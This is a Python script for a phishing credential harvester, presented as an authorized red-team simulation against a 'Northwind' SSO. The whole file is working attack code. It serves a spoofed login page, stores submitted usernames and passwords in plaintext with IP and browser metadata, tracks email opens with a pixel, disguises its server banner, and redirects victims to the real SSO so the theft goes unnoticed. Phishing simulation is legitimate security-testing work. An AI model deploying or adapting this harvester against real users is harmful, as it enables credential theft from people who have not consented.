#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Northwind SSO phishing-simulation harvester (AUTHORIZED RED-TEAM USE ONLY).

Serves the simulated landing page, records submitted credentials together with
request metadata (IP / User-Agent / referer), and implements the two tracking
beacons used by the campaign:

    /px.gif      1x1 e-mail open pixel
    /confirm.gif "refresh confirmation" hook fired twice by the delay page

Everything lands in a local JSONL file. The process makes no outbound network
connections of its own and installs no persistence.

Usage:
    python3 harvester.py [--host 127.0.0.1] [--port 8080]
                         [--log captures.jsonl]
                         [--real-sso https://sso.northwind.example/]
"""

import argparse
import json
import mimetypes
import os
import posixpath
import sys
import threading
import uuid
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, quote, unquote, urlparse

ROOT = os.path.dirname(os.path.abspath(__file__))
LANDING = os.path.join(ROOT, "landing")

# 43-byte transparent 1x1 GIF
PIXEL = (
    b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff"
    b"!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01"
    b"\x00\x00\x02\x02D\x01\x00;"
)

STATE = {
    "log": os.path.join(ROOT, "captures.jsonl"),
    "real_sso": "https://sso.northwind.example/",
    "lock": threading.Lock(),
}

CTYPES = {
    ".html": "text/html; charset=utf-8",
    ".css": "text/css; charset=utf-8",
    ".js": "application/javascript; charset=utf-8",
    ".json": "application/json; charset=utf-8",
    ".png": "image/png",
    ".gif": "image/gif",
    ".svg": "image/svg+xml",
    ".ico": "image/x-icon",
}


def now_iso():
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds")


def append_record(rec):
    line = json.dumps(rec, ensure_ascii=False)
    with STATE["lock"]:
        with open(STATE["log"], "a", encoding="utf-8") as fh:
            fh.write(line + "\n")
            fh.flush()
            os.fsync(fh.fileno())


def client_ip(handler):
    # Only honour X-Forwarded-For when explicitly placed behind a trusted proxy.
    if os.environ.get("TRUST_PROXY") == "1":
        xff = handler.headers.get("X-Forwarded-For")
        if xff:
            return xff.split(",")[0].strip()
    return handler.client_address[0]


class Handler(BaseHTTPRequestHandler):
    # Deliberately static banner; see README detection table ("TLS/HTTP fingerprint").
    server_version = "NWEdge/1.4"
    sys_version = ""

    def version_string(self):
        return self.server_version

    def log_message(self, fmt, *args):
        sys.stderr.write("[%s] %s\n" % (self.address_string(), fmt % args))

    # ---------------------------------------------------------------- helpers
    def _send(self, code, body=b"", ctype="text/html; charset=utf-8", extra=None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        for key, val in (extra or {}).items():
            self.send_header(key, val)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _send_landing_file(self, name):
        rel = posixpath.normpath(name).lstrip("/")
        full = os.path.realpath(os.path.join(LANDING, rel))
        if not full.startswith(os.path.realpath(LANDING) + os.sep):
            self._send(404, b"not found", "text/plain; charset=utf-8")
            return
        try:
            with open(full, "rb") as fh:
                body = fh.read()
        except OSError:
            self._send(404, b"not found", "text/plain; charset=utf-8")
            return
        ctype = CTYPES.get(os.path.splitext(full)[1].lower(),
                           mimetypes.guess_type(full)[0] or "application/octet-stream")
        self._send(200, body, ctype)

    def _record(self, event, data=None):
        rec = {
            "ts": now_iso(),
            "event": event,
            "ip": client_ip(self),
            "host": self.headers.get("Host", ""),
            "ua": self.headers.get("User-Agent", ""),
            "accept_language": self.headers.get("Accept-Language", ""),
            "referer": self.headers.get("Referer", ""),
            "path": self.path,
        }
        if data is not None:
            rec["data"] = data
        append_record(rec)
        return rec

    # -------------------------------------------------------------------- GET
    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path
        qs = parse_qs(parsed.query)

        if path in ("/", "/index.html"):
            self._send_landing_file("index.html")

        elif path in ("/redirect", "/redirect.html"):
            token = qs.get("c", [""])[0][:64]
            self._record("landed", {"token": token})
            self._serve_redirect(token)

        elif path == "/px.gif":
            self._record("open", {
                "token": qs.get("c", [""])[0][:64],
                "victim": qs.get("v", [""])[0][:64],
            })
            self._send(200, PIXEL, "image/gif")

        elif path == "/confirm.gif":
            seq = qs.get("s", ["1"])[0][:8]
            self._record("confirm", {
                "token": qs.get("c", [""])[0][:64],
                "seq": seq,
            })
            self._send(200, PIXEL, "image/gif")

        elif path == "/healthz":
            self._send(200, b"ok", "text/plain; charset=utf-8")

        elif path == "/done":
            self.send_response(302)
            self.send_header("Location", STATE["real_sso"])
            self.send_header("Content-Length", "0")
            self.end_headers()

        else:
            self._send_landing_file(path)

    def _serve_redirect(self, token):
        try:
            with open(os.path.join(LANDING, "redirect.html"), "rb") as fh:
                body = fh.read()
        except OSError:
            self._send(500, b"redirect template missing", "text/plain; charset=utf-8")
            return
        body = (body
                .replace(b"__TARGET__", STATE["real_sso"].encode("utf-8"))
                .replace(b"__TOKEN__", token.encode("utf-8")))
        self._send(200, body)

    # ------------------------------------------------------------------- POST
    def do_POST(self):
        path = urlparse(self.path).path
        if path != "/api/login":
            self._send(404, b"not found", "text/plain; charset=utf-8")
            return

        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            length = 0
        raw = self.rfile.read(min(length, 65536))
        ctype = self.headers.get("Content-Type", "")

        data = {}
        if "application/json" in ctype:
            try:
                data = json.loads(raw.decode("utf-8", "replace"))
            except (ValueError, UnicodeDecodeError):
                data = {}
        else:
            try:
                data = {k: v[0] for k, v in
                        parse_qs(raw.decode("utf-8", "replace")).items()}
            except UnicodeDecodeError:
                data = {}

        username = str(data.get("username", ""))[:320]
        password = str(data.get("password", ""))[:1024]
        cid = str(data.get("cid", ""))[:64]
        capture_id = uuid.uuid4().hex[:16]

        self._record("credential", {
            "capture_id": capture_id,
            "cid": cid,
            "username": username,
            "password": password,
        })

        next_url = "/redirect?c=" + quote(cid or capture_id, safe="")
        body = json.dumps({"ok": True, "next": next_url}).encode("utf-8")
        self._send(200, body, "application/json; charset=utf-8")


def main():
    ap = argparse.ArgumentParser(description="Authorized phishing-simulation harvester")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--log", default=os.path.join(ROOT, "captures.jsonl"))
    ap.add_argument("--real-sso", default="https://sso.northwind.example/",
                    help="benign destination the delay page forwards to")
    args = ap.parse_args()

    STATE["log"] = os.path.abspath(args.log)
    STATE["real_sso"] = args.real_sso
    os.makedirs(os.path.dirname(STATE["log"]), exist_ok=True)

    httpd = ThreadingHTTPServer((args.host, args.port), Handler)
    print("harvester  http://%s:%d" % (args.host, args.port))
    print("landing    %s" % os.path.join(LANDING, "index.html"))
    print("jsonl      %s" % STATE["log"])
    print("redirect   %s" % STATE["real_sso"])
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        httpd.server_close()
        print("stopped")


if __name__ == "__main__":
    main()
